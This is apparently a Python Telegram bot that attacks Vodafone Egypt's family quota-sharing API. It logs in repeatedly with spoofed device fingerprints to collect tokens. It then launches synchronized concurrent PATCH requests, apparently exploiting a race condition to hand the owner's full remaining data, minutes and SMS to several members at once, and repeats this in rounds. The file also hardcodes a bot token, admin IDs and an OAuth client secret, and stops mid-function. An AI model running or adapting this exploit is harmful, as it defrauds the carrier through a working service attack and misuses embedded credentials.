import asyncio
from collections import deque
import json
import os
import random
import socket
import string
import threading
import time

import requests
from requests.adapters import HTTPAdapter
from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    ConversationHandler,
    MessageHandler,
    filters,
)
import urllib3.util.connection as urllib3_cn


# ==================== إجبار IPv4 ====================
def _force_ipv4():
    urllib3_cn.allowed_gai_family = lambda: socket.AF_INET


_force_ipv4()

# ==================== الإعدادات ====================
BOT_TOKEN = "9023824785:AAGv1ZAFmlBZMjTqIJdRw-TCm0tgOxeph9Q"
admin_env = "8949099540,6843860212"
try:
    ADMIN_IDS = [int(x.strip()) for x in admin_env.split(",") if x.strip()]
except ValueError:
    ADMIN_IDS = [6843860212]

if not BOT_TOKEN:
    raise ValueError("❌ خطأ: لم يتم العثور على BOT_TOKEN.")
if not ADMIN_IDS:
    raise ValueError("❌ خطأ: لم يتم العثور على ADMIN_ID.")

print(f"✅ تم تحميل الإعدادات. الآيدي: {ADMIN_IDS}")

WAIT_SINGLE_SUCCESS = 30
WAIT_AFTER_RESET_111 = 30
WAIT_HALF_MINUTE = 30
BURST_REQUESTS = 1
NEED_SUCCESS = 2
PRE_LAUNCH_WAIT = 5
REFRESH_EVERY_ROUNDS = 3
RESET_WAIT_AFTER_SUCCESS = 30  # الانتظار بين كل عملية 30 ثانية

RESET_QUOTA_111 = {"mi": "1", "voice": "1", "sms": "1"}

# ✅ الحد الأدنى اللي بنسيبه للأونر (10 لكل نوع)
SAFETY_MARGIN_MB = 10
SAFETY_MARGIN_MIN = 10
SAFETY_MARGIN_SMS = 10

# ==================== بصمات أجهزة مصرية ====================
EGYPT_DEVICE_PROFILES = [
    {"ua": "okhttp/4.12.0", "x-dev": "Xiaomi 25098RA98G", "ver": "2026.8.1.1", "build": "1198", "os": "16"},
    {"ua": "okhttp/4.11.0", "x-dev": "Samsung SM-A165F", "ver": "2025.11.1", "build": "1063", "os": "16"},
    {"ua": "okhttp/4.10.0", "x-dev": "Xiaomi Redmi Note 13", "ver": "2026.7.2", "build": "1182", "os": "15"},
    {"ua": "okhttp/4.11.0", "x-dev": "Samsung SM-A546E", "ver": "2026.6.4", "build": "1168", "os": "15"},
    {"ua": "okhttp/4.10.0", "x-dev": "Oppo CPH2557", "ver": "2026.5.1", "build": "1150", "os": "14"},
    {"ua": "okhttp/4.9.3", "x-dev": "Realme RMX3834", "ver": "2026.4.3", "build": "1141", "os": "14"},
    {"ua": "okhttp/4.12.0", "x-dev": "Samsung SM-A155F", "ver": "2026.3.8", "build": "1120", "os": "14"},
    {"ua": "okhttp/4.11.0", "x-dev": "Samsung SM-A245F", "ver": "2026.1.2", "build": "1092", "os": "13"},
]


def _random_hex(length: int = 16) -> str:
    return "".join(random.choices("0123456789abcdef", k=length))


def _random_digital_id(length: int = 13) -> str:
    chars = string.ascii_uppercase + string.digits
    return "".join(random.choices(chars, k=length))


def build_device_profile(idx: int, cycle_offset: int = 0) -> dict:
    base = EGYPT_DEVICE_PROFILES[(cycle_offset + idx) % len(EGYPT_DEVICE_PROFILES)]
    return {
        **base,
        "device_id": _random_hex(16),
        "digitalId": _random_digital_id(13),
    }


# ==================== الصلاحيات ====================
ALLOWED_USERS = list(ADMIN_IDS)
ALLOWED_FILE = "allowed_users.json"

STAGGER_MIN = 1.2
STAGGER_MAX = 2.8

LOGIN_URL = "https://mobile.vodafone.com.eg/auth/realms/vf-realm/protocol/openid-connect/token"
MOBILE_CG_URL = "https://mobile.vodafone.com.eg/services/dxl/cg/customerGroupAPI/customerGroup"
WEB_CG_URL = "https://web.vodafone.com.eg/services/dxl/cg/customerGroupAPI/customerGroup"
USAGE_URL = "https://mobile.vodafone.com.eg/services/dxl/usage/usageConsumptionReport"

ASK_OWNER, ASK_PASSWORD, ASK_RESET_FIRST = range(3)
ASK_SQ_OWNER, ASK_SQ_PASS, ASK_SQ_MEMBER, ASK_SQ_QUOTA = range(10, 14)

USER_DATA = {}
ACTIVE_RUNS = {}


# ==================== أدوات ====================
def load_allowed():
    global ALLOWED_USERS
    try:
        with open(ALLOWED_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list):
            ALLOWED_USERS = sorted(list(set(ALLOWED_USERS + data)))
    except FileNotFoundError:
        save_allowed()
    except Exception as e:
        print("load allowed err:", e)


def save_allowed():
    try:
        with open(ALLOWED_FILE, "w", encoding="utf-8") as f:
            json.dump(ALLOWED_USERS, f, ensure_ascii=False, indent=2)
    except Exception as e:
        print("save allowed err:", e)


def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS


def can_use(uid: int) -> bool:
    return is_admin(uid) or uid in ALLOWED_USERS


def build_tuned_session(pool_size=4):
    s = requests.Session()
    adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size, max_retries=0)
    s.mount("https://", adapter)
    s.mount("http://", adapter)
    return s


def sync_wait(target_mono, stop_event=None):
    while True:
        if stop_event and stop_event.is_set():
            return False
        remaining = target_mono - time.monotonic()
        if remaining <= 0:
            return True
        if remaining > 0.0025:
            time.sleep(min(remaining - 0.0015, 0.05))
        else:
            while time.monotonic() < target_mono:
                if stop_event and stop_event.is_set():
                    return False
            return True


def interruptible_sleep(seconds, stop_event, step=0.2):
    elapsed = 0.0
    while elapsed < seconds:
        if stop_event and stop_event.is_set():
            return False
        time.sleep(min(step, seconds - elapsed))
        elapsed += step
    return True


def safe_amount(val):
    if val is None:
        return None
    if isinstance(val, dict):
        a = val.get("amount")
        return a if a is not None else None
    return val


# ==================== LiveView ====================
class LiveView:
    def __init__(self, message, loop, max_lines=20):
        self.message = message
        self.loop = loop
        self.header = ""
        self.status = ""
        self.lines = deque(maxlen=max_lines)
        self.lock = threading.Lock()
        self._dirty = True
        self._final_state = None
        self._task = None
        self._last_text = None

    def set_header(self, text):
        with self.lock:
            self.header = text
            self._dirty = True

    def set_status(self, text):
        with self.lock:
            self.status = text
            self._dirty = True

    def log(self, text):
        with self.lock:
            self.lines.append(text)
            self._dirty = True

    def _render(self):
        with self.lock:
            parts = []
            if self.header:
                parts.append(self.header)
            if self.status:
                parts.append(self.status)
            if self.lines:
                parts.append("\n".join(self.lines))
            rendered = "\n\n".join(parts)
            return rendered[-3950:] if len(rendered) > 3950 else rendered

    def start(self):
        self._task = asyncio.run_coroutine_threadsafe(self._loop(), self.loop)

    def finalize(self, state):
        with self.lock:
            self._final_state = state
            self._dirty = True

    async def _loop(self):
        while True:
            await asyncio.sleep(1.0)
            with self.lock:
                dirty = self._dirty
                final_state = self._final_state
                self._dirty = False

            if not dirty and final_state is None:
                continue

            text = self._render()
            if text == self._last_text and final_state is None:
                continue
            self._last_text = text

            try:
                kb = None if final_state is not None else build_stop_keyboard()
                await self.message.edit_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
            except Exception as e:
                if "Message is not modified" not in str(e):
                    print("edit err:", e)

            if final_state is not None:
                return


# ==================== LOGIN & TOKENS ====================
def login_with_profile(msisdn, password, profile):
    headers = {
        "User-Agent": profile["ua"],
        "Accept": "application/json, text/plain, */*",
        "Accept-Encoding": "gzip",
        "silentLogin": "true",
        "clientId": "AnaVodafoneAndroid",
        "Accept-Language": "ar-EG",
        "x-agent-region": "EG",
        "x-agent-country": "EG",
        "x-agent-operatingsystem": profile["os"],
        "x-agent-device": profile["x-dev"],
        "x-agent-version": profile["ver"],
        "x-agent-build": profile["build"],
        "device-id": profile["device_id"],
        "digitalId": profile["digitalId"],
        "msisdn": msisdn,
    }
    payload = {
        "grant_type": "password",
        "username": msisdn,
        "password": password,
        "client_secret": "dca0pbLUWXVhXR266Gw1iT5rqwvvJQoN",
        "client_id": "AnaVF",
    }
    sess = build_tuned_session(2)
    try:
        r = sess.post(LOGIN_URL, data=payload, headers=headers, timeout=25)
        r.raise_for_status()
        token = r.json().get("access_token")
        if not token:
            raise ValueError("Missing access_token")
        return token
    finally:
        sess.close()


def get_tokens(owner, password, target_count, log=print, stop_event=None, cycle_offset=0):
    tokens = []
    attempt_idx = 0
    consecutive_failures = 0

    while len(tokens) < target_count:
        if stop_event and stop_event.is_set():
            break

        profile = build_device_profile(attempt_idx, cycle_offset=cycle_offset)
        attempt_idx += 1
        needed = len(tokens) + 1

        log(f"🔑 جلب توكن ({needed}/{target_count}) عبر {profile['x-dev']}...")

        tok = None
        try:
            tok = login_with_profile(owner, password, profile)
        except Exception:
            tok = None

        if tok:
            tokens.append({"token": tok, "profile": profile})
            consecutive_failures = 0
            log(f"✅ توكن ({len(tokens)}/{target_count}) جاهز ({profile['x-dev']})")
        else:
            consecutive_failures += 1
            log(f"❌ فشل {profile['x-dev']} — جاري إكمال المحاولات...")

        if len(tokens) >= target_count or (stop_event and stop_event.is_set()):
            break

        backoff = min(2.0 + (consecutive_failures * 1.2), 10.0) if not tok else random.uniform(STAGGER_MIN, STAGGER_MAX)
        if not interruptible_sleep(backoff, stop_event, step=0.2):
            break

    return tokens


# ==================== GET USAGE (OWNER QUOTA) ====================
def get_owner_quota(owner, token_info):
    """دالة بتجيب استهلاك الأونر المتاح، وبتخصم 10 من كل نوع كهامش أمان"""
    headers = build_headers("mobile", token_info, owner)[0]
    params = {
        "@type": "aggregated",
        "bucket.product.publicIdentifier": owner,
    }
    try:
        sess = build_tuned_session(2)
        r = sess.get(USAGE_URL, headers=headers, params=params, timeout=25)
        sess.close()

        if r.status_code != 200:
            return None

        data = r.json()

        basic_data_mb = 0
        basic_voice_min = 0
        basic_sms_count = 0

        for item in data if isinstance(data, list) else []:
            if not isinstance(item, dict):
                continue
            if item.get("@type") == "OTHERS":
                for bucket in item.get("bucket", []):
                    u_type = bucket.get("usageType")
                    if u_type == "nc - data":
                        for balance in bucket.get("bucketBalance", []):
                            if balance.get("@type") == "Remaining":
                                val = safe_amount(balance.get("remainingValue"))
                                if val is not None:
                                    basic_data_mb = val
                    if u_type == "nc - voice":
                        for balance in bucket.get("bucketBalance", []):
                            if balance.get("@type") == "Remaining":
                                val = safe_amount(balance.get("remainingValue"))
                                if val is not None:
                                    basic_voice_min = val
                    if u_type == "nc - sms":
                        for balance in bucket.get("bucketBalance", []):
                            if balance.get("@type") == "Remaining":
                                val = safe_amount(balance.get("remainingValue"))
                                if val is not None:
                                    basic_sms_count = val

        # ✅ خصم الـ 10 كهامش أمان
        final_mi = max(0, int(basic_data_mb) - SAFETY_MARGIN_MB)
        final_voice = max(0, int(basic_voice_min) - SAFETY_MARGIN_MIN)
        final_sms = max(0, int(basic_sms_count) - SAFETY_MARGIN_SMS)

        return {"mi": final_mi, "voice": final_voice, "sms": final_sms}

    except Exception as e:
        print(f"Error getting owner usage: {e}")
        return None


# ==================== GET FAMILY MEMBERS ====================
def get_family_members(owner, token_info):
    headers = build_headers("mobile", token_info, owner)[0]
    params = {"type": "Family"}
    try:
        sess = build_tuned_session(2)
        r = sess.get(MOBILE_CG_URL, headers=headers, params=params, timeout=25)
        sess.close()

        if r.status_code == 404:
            return []

        if r.status_code != 200:
            print(f"Failed to get members. Status: {r.status_code}")
            return []

        data = r.json()
        items = data if isinstance(data, list) else [data]

        active_phones = set()

        for item in items:
            members = item.get("parts", {}).get("member", [])
            for m in members:
                if m.get("type") == "Member":
                    if str(m.get("status", "0")) != "0":
                        ids = m.get("id", [])
                        if ids and len(ids) > 0:
                            phone_raw = ids[0].get("value", "")
                            phone = "".join(ch for ch in str(phone_raw) if ch.isdigit())
                            if phone.startswith("20") and len(phone) == 12:
                                phone = "0" + phone[2:]
                            if phone:
                                active_phones.add(phone)

        return list(active_phones)

    except Exception as e:
        print(f"Error getting members: {e}")
        return []


# ==================== PAYLOADS & HEADERS ====================
def build_redistribute_payload(owner, member, mi, voice, sms):
    return {
        "category": [{"listHierarchyId": "TemplateID", "value": "880"}],
        "createdBy": {"value": "MobileApp"},
        "parts": {
            "characteristicsValue": {
                "characteristicsValue": [
                    {"characteristicName": "MI", "value": str(mi)},
                    {"characteristicName": "Voice", "value": str(voice)},
                    {"characteristicName": "SMS", "value": str(sms)},
                ]
            },
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": owner}], "type": "Owner"},
                {"id": [{"schemeName": "MSISDN", "value": member}], "type": "Member"},
            ],
        },
        "type": "QuotaRedistribution",
    }


def build_headers(source_type, token_info, owner):
    token = token_info["token"]
    profile = token_info["profile"]
    if source_type == "mobile":
        h = {
            "User-Agent": profile["ua"],
            "Connection": "Keep-Alive",
            "Accept": "application/json",
            "Accept-Encoding": "gzip",
            "api-version": "v2",
            "device-id": profile["device_id"],
            "digitalId": profile["digitalId"],
            "x-agent-operatingsystem": profile["os"],
            "clientId": "AnaVodafoneAndroid",
            "x-agent-device": profile["x-dev"],
            "x-agent-version": profile["ver"],
            "x-agent-build": profile["build"],
            "Accept-Language": "ar-EG",
            "x-agent-region": "EG",
            "x-agent-country": "EG",
            "Content-Type": "application/json; charset=UTF-8",
            "Authorization": f"Bearer {token}",
            "msisdn": owner,
        }
        return h, MOBILE_CG_URL, None, f"📱 {profile['x-dev']}"
    else:
        h = {
            "Accept": "application/json",
            "Accept-Language": "ar-EG,ar;q=0.9",
            "Content-Type": "application/json",
            "Origin": "https://web.vodafone.com.eg",
            "Referer": "https://web.vodafone.com.eg/spa/familySharing",
            "User-Agent": (
                "Mozilla/5.0 (Linux; Android 15; SM-A165F) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/131.0.0.0 Mobile Safari/537.36"
            ),
            "clientId": "WebsiteConsumer",
            "api-version": "v2",
            "Authorization": f"Bearer {token}",
            "msisdn": owner,
        }
        cookies = {
            "GUEST_LANGUAGE_ID": "ar_EG",
            "firstLogin": "true",
            "msisdn": owner,
            "countryCode": "EG",
        }
        return h, WEB_CG_URL, cookies, "🌐 ويب (مصر)"


# ==================== INSTANT RESET FOR MEMBERS ====================
def reset_members_burst(owner, members, quota_vals, tokens, stop_event, log, label="تنزيل"):
    if not members:
        return True

    log(f"⚡ تجهيز {label} لـ {len(members)} عضو إلى ({quota_vals['mi']}م | {quota_vals['voice']}د | {quota_vals['sms']}ر)...")
    prepared_items = []

    for idx, member in enumerate(members):
        if stop_event and stop_event.is_set():
            for item in prepared_items:
                item[4].close()
            return False

        tok_info = tokens[idx % len(tokens)]
        src = "mobile" if idx % 2 == 0 else "web"
        headers, url, cookies, platform = build_headers(src, tok_info, owner)
        payload_json = json.dumps(
            build_redistribute_payload(
                owner, member, quota_vals["mi"], quota_vals["voice"], quota_vals["sms"]
            ),
            separators=(",", ":"),
        )

        sess = build_tuned_session(2)
        req = requests.Request("PATCH", url, data=payload_json, headers=headers, cookies=cookies)
        prepared = sess.prepare_request(req)
        prepared_items.append((idx, member, platform, sess, prepared))

    n_shots = len(prepared_items)
    barrier = threading.Barrier(n_shots)
    launch_mono = time.monotonic() + 0.05
    results = []
    results_lock = threading.Lock()

    def worker(idx, member, platform, sess, prepared):
        try:
            barrier.wait(timeout=5)
        except threading.BrokenBarrierError:
            pass

        if not sync_wait(launch_mono, stop_event) or (stop_event and stop_event.is_set()):
            sess.close()
            return

        try:
            r = sess.send(prepared, timeout=25)
            res = {
                "idx": idx,
                "member": member,
                "platform": platform,
                "ok": r.status_code in (200, 201),
                "code": r.status_code,
            }
        except Exception:
            res = {
                "idx": idx,
                "member": member,
                "platform": platform,
                "ok": False,
                "code": None,
            }
        finally:
            sess.close()

        with results_lock:
            results.append(res)

    log("🚀 إطلاق التنزيل الفوري الآن!")
    threads = [threading.Thread(target=worker, args=item, daemon=True) for item in prepared_items]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=30)

    results.sort(key=lambda x: x["idx"])
    for r in results:
        mark = "✅" if r["ok"] else "❌"
        code_txt = f" ({r['code']})" if r.get("code") else ""
        log(f"📉 {mark} {r['member']} [{r['platform']}]{code_txt}")

    ok_count = sum(1 for r in results if r["ok"])
    log(f"⚡ انتهى {label}: نجح {ok_count}/{n_shots}.")
    return (not (stop_event and stop_event.is_set())) and (ok_count > 0)


# ==================== THE MULTI-SHOT BURST ROUND ====================
def launch_multi_requests(owner, members, quota_data, tokens, requests_per_member, stop_event, log):
    total_requests = len(members) * requests_per_member
    if len(tokens) < total_requests:
        log(f"⚠️ مفيش توكنات كافية (مطلوب {total_requests}، متاح {len(tokens)})!")
        return 0, []

    log(f"🛠️ جاري تجهيز {total_requests} طلب (لكل رقم {requests_per_member} طلب) من أصل {len(tokens)} توكنات...")
    prepared_items = []

    req_idx = 0
    for member in members:
        for _ in range(requests_per_member):
            if stop_event and stop_event.is_set():
                for item in prepared_items:
                    item[5].close()
                return 0, []

            src = "mobile" if req_idx % 2 == 0 else "web"
            tok_info = tokens[req_idx % len(tokens)]

            headers, url, cookies, platform = build_headers(src, tok_info, owner)
            payload_json = json.dumps(
                build_redistribute_payload(owner, member, quota_data["mi"], quota_data["voice"], quota_data["sms"]),
                separators=(",", ":"),
            )

            session = build_tuned_session(2)
            req = requests.Request("PATCH", url, data=payload_json, headers=headers, cookies=cookies)
            prepared = session.prepare_request(req)
            prepared_items.append((req_idx, src, tok_info, member, platform, session, prepared))
            req_idx += 1

    log(f"⏳ انتظار {PRE_LAUNCH_WAIT} ثواني قبل إطلاق النار...")
    for sec in range(PRE_LAUNCH_WAIT, 0, -1):
        if stop_event and stop_event.is_set():
            for item in prepared_items:
                item[5].close()
            return 0, []
        log(f"⏱️ {sec}...")
        if not interruptible_sleep(1.0, stop_event, step=0.1):
            for item in prepared_items:
                item[5].close()
            return 0, []

    log(f"🚀 إطلاق الـ {total_requests} طلبات الآن في نفس اللحظة!")

    barrier = threading.Barrier(total_requests)
    launch_mono = time.monotonic() + 0.1
    results, results_lock = [], threading.Lock()

    def worker(i, src, tok_info, member, platform, session, prepared):
        try:
            barrier.wait(timeout=5)
        except threading.BrokenBarrierError:
            pass
        if not sync_wait(launch_mono, stop_event) or (stop_event and stop_event.is_set()):
            session.close()
            return
        try:
            r = session.send(prepared, timeout=25)
            res = {
                "idx": i,
                "ok": r.status_code in (200, 201),
                "code": r.status_code,
                "member": member,
                "platform": platform,
            }
        except Exception:
            res = {"idx": i, "ok": False, "code": None, "member": member, "platform": platform}
        finally:
            session.close()
        with results_lock:
            results.append(res)

    threads = [threading.Thread(target=worker, args=p, daemon=True) for p in prepared_items]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=32)

    results.sort(key=lambda x: x["idx"])
    successes = [r for r in results if r["ok"]]
    for r in results:
        mark = "✅" if r["ok"] else "❌"
        code_txt = f" ({r['code']})" if r.get("code") else ""
        log(f"{mark} {r['platform']} -> {r['member']}{code_txt}")

    log(f"📊 نتيجة الضربة: نجح {len(successes)} من {total_requests} طلبات.")
    return len(successes), successes


# ==================== SMART RESET SEQUENCE ====================
def reset_single_member_111(owner, member, tokens, stop_event, log):
    attempt = 0
    while not stop_event.is_set():
        attempt += 1
        log(f"🔄 محاولة إرجاع ({member}) إلى (1, 1, 1) رقم {attempt}...")
        reset_ok = reset_members_burst(
            owner, [member], RESET_QUOTA_111, tokens, stop_event, log, label=f"إرجاع {member}"
        )
        if stop_event.is_set():
            return False

        if reset_ok:
            log(f"✅ تم بنجاح نزول ({member}) إلى (1, 1, 1) — تم تخطيه للعملية التالية.")
            return True
        else:
            log(f"⚠️ لم ينجح نزول ({member}) — انتظار {RESET_WAIT_AFTER_SUCCESS} ثانية وإعادة المحاولة...")
            if not interruptible_sleep(RESET_WAIT_AFTER_SUCCESS, stop_event):
                return False

    return False


def smart_reset_sequence(owner, success_members, tokens, stop_event, log):
    log(f"🧹 بدء حلقة الإرجاع للأرقام الناجحة فقط ({len(success_members)} أرقام)...")

    for member in success_members:
        if stop_event.is_set():
            return False

        log(f"⏳ انتظار {RESET_WAIT_AFTER_SUCCESS} ثانية قبل إرجاع الرقم الناجح ({member})...")
        if not interruptible_sleep(RESET_WAIT_AFTER_SUCCESS, stop_event):
            return False

        if not reset_single_member_111(owner, member, tokens, stop_event, log):
            return False

    return True


def refresh_owner_quota_for_round(owner, password, current_quota, tokens, stop_event, log):
    log("📊 استعلام نسبة الأونر قبل بدء عملية التقسيم (مع ترك 10م/10د/10ر)...")
    auth_token = tokens[0] if tokens else None
    updated_quota = get_owner_quota(owner, auth_token) if auth_token else None

    if not updated_quota and password:
        fresh = get_tokens(owner, password, target_count=1, log=log, stop_event=stop_event)
        if fresh:
            updated_quota = get_owner_quota(owner, fresh[0])

    if updated_quota:
        log(
            f"✅ تم تحديث نسبة الأونر (بعد ترك 10 كهامش أمان): "
            f"{updated_quota['mi']}م | {updated_quota['voice']}د | {updated_quota['sms']}ر"
        )
        return updated_quota

    log("⚠️ تعذر تحديث النسبة حالياً — سيتم استخدام النسبة الحالية.")
    return current_quota


# ==================== ENGINE ====================
def run_engine(owner, password, reset_first, view: LiveView, stop_event):
    def log(m):
        view.log(m)

    view.set_status("🔍 جاري استعلام أرقام العيلة...")
    log("🔑 محاولة تسجيل دخول مبدئية للاستعلام...")
    initial_tokens = get_tokens(owner, password, target_count=1, log=log, stop_event=stop_event)

    if not initial_tokens:
        view.set_status("🛑 *فشل تسجيل الدخول*\nتأكد من الرقم والباسورد.")
        view.finalize("stopped")
        return

    log("📞 جاري جلب أرقام العيلة من السيرفر...")
    members = get_family_members(owner, initial_tokens[0])

    if stop_event.is_set():
        view.set_status("🛑 *تم الإيقاف*")
        view.finalize("stopped")
        return

    if not members:
        log("❌ لم يتم العثور على أي أعضاء نشطين في العيلة.")
        view.set_status("🛑 *توقف*: العيلة فاضية أو مش قادرين نجيب الأرقام.")
        view.finalize("stopped")
        return

    log(f"✅ تم العثور على {len(members)} أرقام نشطة: {', '.join(members)}")

    view.set_status("🔍 جاري جلب نسبة الأونر (سيتم ترك 10 كهامش أمان)...")
    log("📊 جاري جلب استهلاك الأونر...")
    owner_quota = get_owner_quota(owner, initial_tokens[0])
    if not owner_quota:
        log("❌ فشل جلب نسبة الأونر.")
        view.set_status("🛑 *توقف*: مش قادرين نجيب نسبة الأونر.")
        view.finalize("stopped")
        return

    log(f"✅ النسبة المتاحة للتقسيم (بعد خصم 10 كهامش أمان): {owner_quota['mi']}م | {owner_quota['voice']}د | {owner_quota['sms']}ر")

    target_tokens = len(members) * BURST_REQUESTS
    view.set_status(f"⏳ جاري تجميع {target_tokens} توكنات لـ {len(members)} أرقام...")
    log(f"🔑 بدء تجميع {target_tokens} توكنات...")

    tokens = get_tokens(owner, password, target_count=target_tokens, log=log, stop_event=stop_event, cycle_offset=1)

    if stop_event.is_set():
        view.set_status("🛑 *تم الإيقاف*")
        view.finalize("stopped")
        return

    if len(tokens) < target_tokens:
        log(f"⚠️ معانا {len(tokens)} توكن بس من أصل {target_tokens}!")

    log("✅ اكتمل تجميع التوكنات!")

    if reset_first:
        view.set_status("⚡ تنزيل نسبة الأعضاء إلى (1, 1, 0) في نفس الملي ثانية...")
        pre_reset = {"mi": "1", "voice": "1", "sms": "0"}
        if not reset_members_burst(owner, members, pre_reset, tokens, stop_event, log, label="تنزيل مبدئي"):
            view.set_status("🛑 *تم الإيقاف*")
            view.finalize("stopped")
            return

    round_no = 0
    rounds_with_current_tokens = 0

    while not stop_event.is_set():
        if rounds_with_current_tokens >= REFRESH_EVERY_ROUNDS:
            log(f"🔄 مضت {REFRESH_EVERY_ROUNDS} محاولات — جاري تجديد الـ {target_tokens} توكنات...")
            new_tokens = get_tokens(
                owner,
                password,
                target_count=target_tokens,
                log=log,
                stop_event=stop_event,
                cycle_offset=round_no * target_tokens,
            )
            if stop_event.is_set():
                view.set_status("🛑 *تم الإيقاف*")
                view.finalize("stopped")
                return
            if len(new_tokens) >= target_tokens:
                tokens = new_tokens
                rounds_with_current_tokens = 0
                log("✅ تم تجديد جميع التوكنات بنجاح!")

        round_no += 1
        rounds_with_current_tokens += 1

        total_reqs = len(members) * BURST_REQUESTS
        view.set_status(f"🚀 الجولة #{round_no} ({total_reqs} طلبات لـ {len(members)} أرقام)")
        log(f"▶️ بدء الجولة #{round_no}")

        owner_quota = refresh_owner_quota_for_round(owner, password, owner_quota, tokens, stop_event, log)
        if stop_event.is_set():
            break

        success_count, successes = launch_multi_requests(
            owner,
            members,
            owner_quota,
            tokens,
            requests_per_member=BURST_REQUESTS,
            stop_event=stop_event,
            log=log,
        )

        if stop_event.is_set():
            break

        success_members = list(dict.fromkeys(s["member"] for s in successes))

        if len(success_members) >= NEED_SUCCESS:
            log(f"🎯 تحقق المطلوب: نجح {len(success_members)} أرقام ({success_count}/{total_reqs} طلبات، المطلوب {NEED_SUCCESS} أرقام فأكثر).")
            log(f"🔄 جاري إرجاع نسب الأرقام الناجحة فقط ({len(success_members)} أرقام)...")
            smart_reset_sequence(owner, success_members, tokens, stop_event, log)

            log(f"⏳ انتظار {RESET_WAIT_AFTER_SUCCESS} ثانية قبل بدء جولة جديدة...")
            if not interruptible_sleep(RESET_WAIT_AFTER_SUCCESS, stop_event):
                break
            continue

        if len(success_members) == 1:
            single_member = success_members[0]
            log(f"1️⃣ نجح فرد واحد فقط ({single_member}) — انتظار {WAIT_SINGLE_SUCCESS} ثانية ثم إرجاعه إلى (1, 1, 1)...")
            view.set_status(f"⏳ انتظار {WAIT_SINGLE_SUCCESS} ثانية قبل إرجاع {single_member} لـ (1,1,1)")
            if not interruptible_sleep(WAIT_SINGLE_SUCCESS, stop_event):
                break

            reset_single_member_111(owner, single_member, tokens, stop_event, log)
            if stop_event.is_set():
                break

            log(f"⏳ انتظار {WAIT_AFTER_RESET_111} ثانية بعد الإرجاع لـ (1, 1, 1) قبل بدء المحاولة التالية...")
            view.set_status(f"⏳ انتظار {WAIT_AFTER_RESET_111} ثانية قبل الجولة #{round_no + 1}")
            if not interruptible_sleep(WAIT_AFTER_RESET_111, stop_event):
                break
            continue

        log(f"⚠️ لم ينجح أي رقم ({success_count}/{total_reqs}) — انتظار {WAIT_HALF_MINUTE} ثانية للمحاولة التالية...")
        view.set_status(f"⏳ انتظار {WAIT_HALF_MINUTE} ثانية قبل الجولة #{round_no + 1}")
        if not interruptible_sleep(WAIT_HALF_MINUTE, stop_event):
            break

    view.set_status("🛑 *تم الإيقاف*")
    view.finalize("stopped")


# ==================== BOT INTERFACE ====================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not can_use(update.effective_user.id):
        await update.message.reply_text(f"❌ مش مسموحلك.\nID: {update.effective_user.id}")
        return
    await update.message.reply_text("أهلاً 👋\n• /run — بدء التقسيم التلقائي للأرقام\n• /setquota — تنزيل أو تعديل كوتا رقم معين")


async def run_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not can_use(update.effective_user.id):
        return ConversationHandler.END
    await update.message.reply_text("ابعتلي رقم الأونر:")
    return ASK_OWNER


async def got_owner(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id] = {"owner": update.message.text.strip()}
    await update.message.reply_text("ابعتلي كلمة السر:")
    return ASK_PASSWORD


async def got_password(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id]["password"] = update.message.text.strip()
    try:
        await update.message.delete()
    except Exception:
        pass
    await update.message.reply_text(
        "✅ تم حفظ البيانات.\n\n"
        "هل تريد تنزيل نسبة الأعضاء إلى `(1م | 1د | 0ر)` قبل البدء؟",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=build_reset_choice_keyboard(),
    )
    return ASK_RESET_FIRST


def build_reset_choice_keyboard():
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("📉 نعم، نزّل لـ (1, 1, 0) الأول", callback_data="reset_yes"),
                InlineKeyboardButton("▶️ لا، ابدأ مباشرة", callback_data="reset_no"),
            ]
        ]
    )


async def got_reset_choice(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    reset_first = q.data == "reset_yes"

    uid = q.from_user.id
    prev_ev = ACTIVE_RUNS.get(uid)
    if prev_ev:
        prev_ev.set()

    data = USER_DATA.get(uid, {})
    stop_event = threading.Event()
    ACTIVE_RUNS[uid] = stop_event
    context.user_data["stop_event"] = stop_event
    loop = asyncio.get_running_loop()

    try:
        await q.message.edit_text(
            f"🚀 جاري التجهيز... (تنزيل النسبة أولاً: {'نعم' if reset_first else 'لا'})",
            reply_markup=build_stop_keyboard(),
        )
        msg = q.message
    except Exception:
        msg = await q.message.reply_text("🚀 جاري التجهيز...", reply_markup=build_stop_keyboard())

    view = LiveView(msg, loop, 20)
    view.set_header(
        f"👤 الأونر: `{data['owner']}`\n"
        f"🎯 الهدف: التقسيم التلقائي (سيتم ترك 10م/10د/10ر للأونر)"
    )
    view.set_status("⏳ جاري التنفيذ...")
    view.start()

    t = threading.Thread(
        target=run_engine,
        args=(
            data["owner"],
            data["password"],
            reset_first,
            view,
            stop_event,
        ),
        daemon=True,
    )
    t.start()

    return ConversationHandler.END


# ==================== SET QUOTA COMMAND ====================
async def set_quota_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not can_use(update.effective_user.id):
        return ConversationHandler.END
    await update.message.reply_text("ابعتلي رقم الأونر:")
    return ASK_SQ_OWNER


async def sq_got_owner(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id] = {"sq_owner": update.message.text.strip()}
    await update.message.reply_text("ابعتلي كلمة السر:")
    return ASK_SQ_PASS


async def sq_got_pass(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id]["sq_pass"] = update.message.text.strip()
    try:
        await update.message.delete()
    except Exception:
        pass
    await update.message.reply_text("ابعتلي رقم الفرد اللي عايز تعدل كوتته:")
    return ASK_SQ_MEMBER


